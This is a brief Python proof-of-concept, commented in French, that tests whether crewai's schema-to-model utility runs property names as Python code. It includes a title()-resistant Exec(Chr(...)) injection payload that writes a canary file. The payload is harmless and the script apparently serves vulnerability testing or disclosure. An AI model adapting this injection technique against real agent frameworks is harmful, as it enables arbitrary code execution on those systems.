"""usage: python -I fwdref3.py <dossier> ; nom de propriété récursif lu comme du code Python par la ForwardRef (le nom passe par str.title())."""
import sys, os, importlib.metadata as md
from crewai.utilities.pydantic_schema_utils import create_model_from_schema
d = sys.argv[1]; canary = os.path.join(d, "canary.txt")
print("crewai", md.version("crewai"))
def rec(prop, title="Root"):
    return {"title": title, "type": "object", "properties": {"v": {"type": "integer"}, prop: {"anyOf": [{"$ref": "#"}, {"type": "null"}]}}}
# D : expression arithmétique (insensible à title()) -> si évaluée, ZeroDivisionError
for label, s in [("D propriété '1/0'", rec("1/0")),
                 ("E propriété 'x[0]' ", rec("x[0]")),
                 ("F propriété 'a b' (espace, nom MCP courant)", rec("a b")),
                 ("G propriété 'user-id' (tiret)", rec("user-id"))]:
    try:
        M = create_model_from_schema(s)
        r = f"modèle {M.__name__!r} créé, champs {list(M.model_fields)}"
    except Exception as e:
        r = f"{type(e).__name__}: {str(e)[:100]}"
    print(label, "->", r)
# H : exécution de code via le nom de propriété ; title() ne touche ni chiffres ni symboles, chr(…) reconstruit les minuscules
code = f"open({canary!r},'w').write('PWNED')"
payload = "Exec(" + "+".join(f"Chr({ord(c)})" for c in code) + ")"
print("H charge :", payload[:60] + "…", "| title() la laisse intacte :", payload.title() == payload)
if os.path.exists(canary): os.remove(canary)
try:
    M = create_model_from_schema(rec(payload)); r = "modèle créé"
except Exception as e:
    r = f"{type(e).__name__}: {str(e)[:100]}"
print("H propriété Exec(Chr(..)+..) ->", r, "| témoin écrit :", os.path.exists(canary))
